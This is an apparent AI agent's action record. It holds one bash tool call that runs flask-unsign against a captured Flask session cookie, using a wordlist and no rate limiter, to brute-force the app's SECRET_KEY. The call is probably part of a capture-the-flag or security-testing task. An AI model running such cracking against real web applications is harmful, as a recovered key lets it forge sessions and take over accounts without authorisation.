# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"flask-unsign 使用内置 --wordlist 爆破 session 的 SECRET_KEY","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1,2","command":"export PATH=$PATH:/home/djx/.local/bin; timeout 280 flask-unsign --unsign --cookie 'session=eyJ1c2VyX2lkIjoxMDAzMn0.aw1k4A.shJMgwm9HN1GNJ4G5UbiMarzpF0' --wordlist-wordpress --no-limiter 2\u003e\u00261 | tail -8","timeout":300},"identifier":"unsign_wordpress"}
```

